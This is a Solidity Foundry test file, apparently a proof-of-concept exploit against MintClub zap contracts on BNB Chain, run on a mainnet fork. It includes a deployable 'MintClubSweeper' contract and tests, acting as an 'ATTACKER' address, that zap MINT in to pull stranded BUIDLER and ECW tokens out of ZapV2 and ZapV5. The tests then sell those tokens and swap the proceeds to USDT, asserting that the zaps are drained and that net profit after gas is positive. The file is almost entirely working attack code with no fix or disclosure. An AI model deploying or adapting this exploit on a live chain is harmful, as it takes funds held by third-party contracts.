// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function deal(address,uint256) external;
    function label(address,string calldata) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
}
interface IBond {
    function buy(address tokenAddress,uint256 reserveAmount,uint256 minReward,address beneficiary) external;
    function sell(address tokenAddress,uint256 tokenAmount,uint256 minRefund,address beneficiary) external;
    function reserveBalance(address) external view returns (uint256);
    function maxSupply(address) external view returns (uint256);
}
interface IZap {
    function zapIn(address from,address to,uint256 amount,uint256 minAmountOut,address beneficiary) external;
}
interface IPair {
    function getReserves() external view returns (uint112,uint112,uint32);
    function token0() external view returns (address);
    function token1() external view returns (address);
}
interface IRouter {
    function swapExactETHForTokens(uint amountOutMin, address[] calldata path, address to, uint deadline) external payable returns (uint[] memory amounts);
    function swapExactTokensForTokens(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external returns (uint[] memory amounts);
}

contract MintClubSweeper {
    IERC20 constant MINT = IERC20(0x1f3Af095CDa17d63cad238358837321e95FC5915);
    IERC20 constant BUIDLER = IERC20(0x5b46362b26B97c7acC40e5FFF67B502b4f247653);
    IERC20 constant ECW = IERC20(0xD5612b54A7Ce0e463fc394692c55858b1fDE6F18);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IBond constant BOND = IBond(0x8BBac0C7583Cc146244a18863E708bFFbbF19975);
    IZap constant ZAPV2 = IZap(0x5d1f0031eC952761294D6326A41f123AE7785546);
    IZap constant ZAPV5 = IZap(0x35A358F72024ac7ca040CAAE314296E5377E6157);
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    event Swept(uint256 mintSwapped, uint256 usdtOut, uint256 buidlerIn, uint256 ecwIn);
    constructor(){}
    receive() external payable {}
    function sweep() external payable {
        if (msg.value > 0) {
            address[] memory p = new address[](2);
            p[0] = address(WBNB); p[1] = address(MINT);
            ROUTER.swapExactETHForTokens{value: msg.value}(0, p, address(this), block.timestamp);
        }
        require(MINT.balanceOf(address(this)) >= 2000, "need MINT");
        MINT.approve(address(ZAPV2), 1000);
        ZAPV2.zapIn(address(MINT), address(BUIDLER), 1000, 0, address(0));
        uint256 b = BUIDLER.balanceOf(address(this));
        require(b > 0, "no BUIDLER");
        BUIDLER.approve(address(BOND), b);
        BOND.sell(address(BUIDLER), b, 0, address(0));

        MINT.approve(address(ZAPV5), 1000);
        ZAPV5.zapIn(address(MINT), address(ECW), 1000, 0, address(0));
        uint256 e = ECW.balanceOf(address(this));
        require(e > 0, "no ECW");
        ECW.approve(address(BOND), e);
        BOND.sell(address(ECW), e, 0, address(0));

        uint256 mintBal = MINT.balanceOf(address(this));
        MINT.approve(address(ROUTER), mintBal);
        address[] memory p2 = new address[](3);
        p2[0] = address(MINT); p2[1] = address(WBNB); p2[2] = address(USDT);
        uint256[] memory amounts = ROUTER.swapExactTokensForTokens(mintBal, 0, p2, address(this), block.timestamp);
        USDT.transfer(msg.sender, USDT.balanceOf(address(this)));
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "bnb");
        emit Swept(mintBal, amounts[2], b, e);
    }
}

contract MintClubFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant BOND=0x8BBac0C7583Cc146244a18863E708bFFbbF19975;
    address constant MINT=0x1f3Af095CDa17d63cad238358837321e95FC5915;
    address constant ZAPV2=0x5d1f0031eC952761294D6326A41f123AE7785546;
    address constant ZAPV5=0x35A358F72024ac7ca040CAAE314296E5377E6157;
    address constant ZAPV3=0x9111A272e9dE242Cf9aa7932a42dB3664Ca3eC9D;
    address constant BUIDLER=0x5b46362b26B97c7acC40e5FFF67B502b4f247653;
    address constant ECW=0xD5612b54A7Ce0e463fc394692c55858b1fDE6F18;
    address constant WBNB=0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant USDT=0x55d398326f99059fF775485246999027B3197955;
    address constant PAIR_MW=0x3EBa179df12AFaD67A0315630176393193d65DcF;
    address constant PAIR_WU=0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE;
    address constant ROUTER=0x10ED43C718714eb63d5aA57B78B54704E256024E;
    address constant DEFAULT_BEN=0x82CA6d313BffE56E9096b16633dfD414148D66b1;
    address constant ATTACKER=address(0xA11CE5);

    event log_named_uint(string key,uint256 val);
    event log_named_address(string key,address val);

    function setUp() public { vm.createSelectFork("https://bsc-rpc.publicnode.com", 142303103); }

    function prices() internal view returns (uint256 bnbUsdt1e18, uint256 mintUsdt1e18) {
        (uint112 rM, uint112 rW,) = IPair(PAIR_MW).getReserves();
        (uint112 rU, uint112 rW2,) = IPair(PAIR_WU).getReserves();
        // token0 of PAIR_WU is USDT, token1 WBNB; token0 PAIR_MW is MINT, token1 WBNB
        bnbUsdt1e18 = uint256(rU) * 1e18 / uint256(rW2);
        mintUsdt1e18 = uint256(rW) * bnbUsdt1e18 / uint256(rM);
    }

    function test_live_state() public view {
        require(block.number == 142303103, "block");
        require(IERC20(BUIDLER).balanceOf(ZAPV2) == 550e18, "v2 BUIDLER");
        require(IERC20(ECW).balanceOf(ZAPV5) == 250e18, "v5 ECW");
        require(IERC20(BUIDLER).balanceOf(ZAPV5) == 0 && IERC20(ECW).balanceOf(ZAPV2) == 0, "cross");
        require(IERC20(MINT).balanceOf(ZAPV2)==0 && IERC20(MINT).balanceOf(ZAPV5)==0, "zap mint");
        require(IBond(BOND).reserveBalance(BUIDLER)==162498990389191734439889, "reserve b");
        require(IBond(BOND).reserveBalance(ECW)==3886427196220663862923503, "reserve e");
    }

    function test_sweep_direct_and_swap() public {
        vm.prank(DEFAULT_BEN);
        IERC20(MINT).transfer(ATTACKER, 2000);
        uint256 gasStart = gasleft();
        vm.startPrank(ATTACKER);
        IERC20(MINT).approve(ZAPV2, 1000);
        IZap(ZAPV2).zapIn(MINT, BUIDLER, 1000, 0, address(0));
        uint256 b = IERC20(BUIDLER).balanceOf(ATTACKER);
        IERC20(BUIDLER).approve(BOND, b);
        IBond(BOND).sell(BUIDLER, b, 0, address(0));
        IERC20(MINT).approve(ZAPV5, 1000);
        IZap(ZAPV5).zapIn(MINT, ECW, 1000, 0, address(0));
        uint256 e = IERC20(ECW).balanceOf(ATTACKER);
        IERC20(ECW).approve(BOND, e);
        IBond(BOND).sell(ECW, e, 0, address(0));
        uint256 mintProfit = IERC20(MINT).balanceOf(ATTACKER) - 2000;
        uint256 mBal = IERC20(MINT).balanceOf(ATTACKER);
        IERC20(MINT).approve(ROUTER, mBal);
        address[] memory path = new address[](3);
        path[0]=MINT; path[1]=WBNB; path[2]=USDT;
        uint256[] memory amounts = IRouter(ROUTER).swapExactTokensForTokens(mBal, 0, path, ATTACKER, block.timestamp);
        uint256 usdtOut = IERC20(USDT).balanceOf(ATTACKER);
        vm.stopPrank();
        uint256 gasUsed = gasStart - gasleft();
        (uint256 bnbUsd, uint256 mintUsd) = prices();
        emit log_named_uint("BUIDLER_swept", b);
        emit log_named_uint("ECW_swept", e);
        emit log_named_uint("MINT_profit_wei", mintProfit);
        emit log_named_uint("USDT_out_wei", usdtOut);
        emit log_named_uint("gas_used_test", gasUsed);
        emit log_named_uint("bnb_usdt_1e18", bnbUsd);
        emit log_named_uint("mint_usdt_1e18", mintUsd);
        emit log_named_uint("mint_profit_usd_1e18", mintProfit * mintUsd / 1e18);
        emit log_named_uint("usdt_out_usd_1e18", usdtOut);
        require(usdtOut > 0, "no usdt");
        require(IERC20(BUIDLER).balanceOf(ZAPV2) < 2, "v2 drain");
        require(IERC20(ECW).balanceOf(ZAPV5) == 0, "v5 drain");
    }

    function test_sweeper_atomic() public {
        vm.deal(ATTACKER, 0.001 ether);
        uint256 depStart = gasleft();
        MintClubSweeper sweeper = new MintClubSweeper();
        uint256 deployGas = depStart - gasleft();
        emit log_named_uint("sweeper_deploy_gas", deployGas);
        uint256 gasStart = gasleft();
        vm.startPrank(ATTACKER);
        uint256 bnbBefore = ATTACKER.balance;
        sweeper.sweep{value: 0.00001 ether}();
        uint256 bnbAfter = ATTACKER.balance;
        vm.stopPrank();
        uint256 gasUsed = gasStart - gasleft();
        (uint256 bnbUsd, uint256 mintUsd) = prices();
        emit log_named_uint("sweeper_usdt_received", IERC20(USDT).balanceOf(ATTACKER));
        emit log_named_uint("bnb_spent_wei", bnbBefore - bnbAfter);
        emit log_named_uint("gas_used_test", gasUsed);
        emit log_named_uint("bnb_usdt_1e18", bnbUsd);
        emit log_named_uint("bnb_spent_usd_1e18", (bnbBefore - bnbAfter) * bnbUsd / 1e18);
        emit log_named_uint("gas_cost_usd_at_005gwei_1e18", gasUsed * 50_000_000 * bnbUsd / 1e18);
        // 0.0001 BNB is swapped to MINT and back, and all swept MINT sold; USDT out should exceed the BNB value spent + gas
        uint256 net = IERC20(USDT).balanceOf(ATTACKER) - (bnbBefore - bnbAfter) * bnbUsd / 1e18 - gasUsed * 50_000_000 * bnbUsd / 1e18;
        emit log_named_uint("net_usd_1e18", net);
        require(IERC20(BUIDLER).balanceOf(ZAPV2) < 2, "v2 drain");
        require(IERC20(ECW).balanceOf(ZAPV5) == 0, "v5 drain");
        require(net > 0, "net negative");
    }

    function test_zapv3_zero_balance_no_profit() public {
        // Negative control: ZapV3 holds no stranded tokens, round trip loses fees.
        vm.prank(DEFAULT_BEN); IERC20(MINT).transfer(ATTACKER, 1000);
        vm.startPrank(ATTACKER);
        IERC20(MINT).approve(ZAPV3, 1000);
        IZap(ZAPV3).zapIn(MINT, BUIDLER, 1000, 0, address(0));
        uint256 got = IERC20(BUIDLER).balanceOf(ATTACKER);
        uint256 afterBuy = IERC20(MINT).balanceOf(ATTACKER);
        if (got > 0) {
            IERC20(BUIDLER).approve(BOND, got);
            try IBond(BOND).sell(BUIDLER, got, 0, address(0)) {} catch {}
        }
        vm.stopPrank();
        emit log_named_uint("zapv3_buidler_out", got);
        emit log_named_uint("zapv3_mint_after", IERC20(MINT).balanceOf(ATTACKER));
        emit log_named_uint("zapv3_mint_after_buy", afterBuy);
        require(IERC20(MINT).balanceOf(ATTACKER) <= 1000, "no free profit");
    }

    function test_direct_full_acquire() public {
        vm.deal(ATTACKER, 0.001 ether);
        (uint256 bnbUsd,) = prices();
        uint256 gasStart = gasleft();
        vm.startPrank(ATTACKER);
        uint256 bnbBefore = ATTACKER.balance;
        address[] memory p1 = new address[](2);
        p1[0]=WBNB; p1[1]=MINT;
        IRouter(ROUTER).swapExactETHForTokens{value: 0.00001 ether}(0, p1, ATTACKER, block.timestamp);
        uint256 mintBal = IERC20(MINT).balanceOf(ATTACKER);
        emit log_named_uint("mint_bought", mintBal);
        IERC20(MINT).approve(ZAPV2, 1000);
        IZap(ZAPV2).zapIn(MINT, BUIDLER, 1000, 0, address(0));
        uint256 b = IERC20(BUIDLER).balanceOf(ATTACKER);
        IERC20(BUIDLER).approve(BOND, b);
        IBond(BOND).sell(BUIDLER, b, 0, address(0));
        IERC20(MINT).approve(ZAPV5, 1000);
        IZap(ZAPV5).zapIn(MINT, ECW, 1000, 0, address(0));
        uint256 e = IERC20(ECW).balanceOf(ATTACKER);
        IERC20(ECW).approve(BOND, e);
        IBond(BOND).sell(ECW, e, 0, address(0));
        uint256 allMint = IERC20(MINT).balanceOf(ATTACKER);
        IERC20(MINT).approve(ROUTER, allMint);
        address[] memory path = new address[](3);
        path[0]=MINT; path[1]=WBNB; path[2]=USDT;
        IRouter(ROUTER).swapExactTokensForTokens(allMint, 0, path, ATTACKER, block.timestamp);
        uint256 usdtOut = IERC20(USDT).balanceOf(ATTACKER);
        vm.stopPrank();
        uint256 gasUsed = gasStart - gasleft();
        emit log_named_uint("bnb_spent_wei", bnbBefore - ATTACKER.balance + 0);
        emit log_named_uint("usdt_out_wei", usdtOut);
        emit log_named_uint("gas_used_test", gasUsed);
        // assume 8 transactions x 21k base gas + measured calls
        uint256 gasTotal = gasUsed + 8*21000;
        uint256 net = usdtOut - 0.00001 ether * bnbUsd / 1e18 - gasTotal * 50_000_000 * bnbUsd / 1e18;
        emit log_named_uint("gas_total_bound", gasTotal);
        emit log_named_uint("net_usd_1e18", net);
        require(net > 0, "net negative");
    }
}
